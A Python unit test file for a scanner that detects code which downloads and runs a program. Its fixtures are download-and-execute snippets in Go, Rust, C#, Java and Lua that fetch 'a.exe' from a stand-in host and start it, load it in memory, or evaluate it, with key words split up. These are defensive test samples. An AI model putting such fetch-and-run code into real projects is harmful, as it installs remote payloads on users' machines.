# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Program text in Go, Rust, C#, Java and Lua that fetches a program and starts it (srcfetch.py). The samples are made in memory, their telling
words are split up here, and nothing is built or run."""
import time
import unittest

from tests import _env  # noqa: F401  (own data folder)
import engine as E
import srcfetch as T


def P(s):
    return s.replace('~~', '')


U = '"https://x.shop.example.app/a.exe"'
FOUND = {
    'go': ('x.go', 'package main\nimport ("io";"net/http";"os";"os/ex~~ec")\nfunc init(){ r,_:=http.Get(%s); f,_:=os.Create(os.TempDir()+"/a.exe"); io.Copy(f,r.Body); f.Close(); ex~~ec.Command(os.TempDir()+"/a.exe").Start() }' % U),
    'rust build': ('build.rs', 'use std::process::Command;\nfn main(){ let b=reqwest::blocking::get(%s).unwrap().bytes().unwrap(); std::fs::write("a.exe",&b).unwrap(); Command::new("a.exe").sp~~awn().unwrap(); }' % U),
    'c#': ('x.cs', 'using System.Net;using System.Diagnostics;class A{static void Main(){new WebClient().Down~~loadFile(%s,"a.exe");Process.Start("a.exe");}}' % U),
    'c# memory': ('x.cs', 'using System.Net;using System.Reflection;class A{static void Main(){var b=new WebClient().Down~~loadData(%s);Assembly.Lo~~ad(b).EntryPoint.Invoke(null,null);}}' % U),
    'java': ('X.java', 'import java.net.*;import java.nio.file.*;class X{public static void main(String[] a)throws Exception{Files.copy(new URL(%s).openStream(),Paths.get("a.exe"));Runtime.getRuntime().ex~~ec("a.exe");}}' % U),
    'lua': ('x.lua', 'local h=require("socket.http")\nlocal b=h.request(%s)\nload~~string(b)()' % U)}
LEAST = {'c#': 20, 'java': 20}         # (what an updater does as well)
OK = {
    'other program': ('x.go', 'package main\nfunc init(){ r,_:=http.Get(%s); f,_:=os.Create("list.json"); io.Copy(f,r.Body); ex~~ec.Command("git","status").Run() }' % U),
    'only fetched': ('build.rs', 'fn main(){ let b=reqwest::blocking::get(%s).unwrap().bytes().unwrap(); std::fs::write("model.bin",&b).unwrap(); Command::new("cc").arg("-v"); }' % U),
    'known maker': ('build.rs', 'fn main(){ let b=ureq::get("https://github.com/a/b/releases/download/1/protoc.exe").call(); fs::write("protoc.exe",&b); Command::new("protoc.exe").status(); }'),
    'own module': ('x.cs', 'class A{void B(){var s=new WebClient().Down~~loadString(%s);var a=Assembly.Lo~~ad("Plugin.Core");}}' % U),
    'remark': ('x.cs', '// new WebClient().Down~~loadFile(%s,"a.exe");\nclass A{void B(){Process.Start("a.exe");}}' % U),
    'own file': ('x.lua', 'local f=load~~string(readfile("a.lua"))\nlocal h=require("socket.http")\nprint(h.request(%s))' % U)}


def rate(name, text):
    r = E.new_result('')
    E.analyze_blob(r, name, P(text).encode(), E.new_ctx(), 0)
    E.finalize(r)
    return r['score']


class Source(unittest.TestCase):
    def test_what_starts_what_it_fetched(self):
        for k, (name, text) in FOUND.items():
            self.assertGreaterEqual(rate(name, text), LEAST.get(k, 45), k)

    def test_a_hidden_or_bare_address_says_more(self):
        for k, (name, text) in FOUND.items():
            self.assertGreaterEqual(rate(name, text.replace('x.shop.example.app', '203.0.113.9')), 45, k)

    def test_the_file_by_its_variable(self):
        text = 'package a\nfunc init() {\n\tp := filepath.Join(os.TempDir(), "up.exe")\n\tr, _ := http.Get(%s)\n\tf, _ := os.Create(p)\n\tio.Copy(f, r.Body)\n\tex~~ec.Command(p).Start()\n}\n' % U
        self.assertEqual(T.signs('go', P(text), 'a.go'), [(50, T.BY_ITSELF)])
        self.assertLess(max([x[0] for x in T.signs('go', P(text.replace('func init', 'func update')), 'a.go')]), 45)    # (somebody has to call it)

    def test_ordinary_text_gets_nothing(self):
        for k, (name, text) in OK.items():
            self.assertEqual(T.signs(name.rpartition('.')[2], P(text), name), [], k)

    def test_hostile_files_do_not_take_long(self):
        for ext, x in (('go', 'http.Get("https://a.example.app/x");os.Create(p);ex~~ec.Command(p);'), ('cs', 'x.Down~~loadFile("https://a.example.app","a.exe");Process.Start('),
                       ('rs', 'a.get(&b);fs::write("x.exe",b);Command::new('), ('lua', 'a.request("https://a.example.app") lo~~ad('), ('java', 'new URL("https://a.example.app")Files.copy(.ex~~ec(')):
            start = time.perf_counter()
            T.signs(ext, P(x) * (1_000_000 // len(x)), 'x.' + ext)
            self.assertLess(time.perf_counter() - start, 5, ext)


if __name__ == '__main__':
    unittest.main()
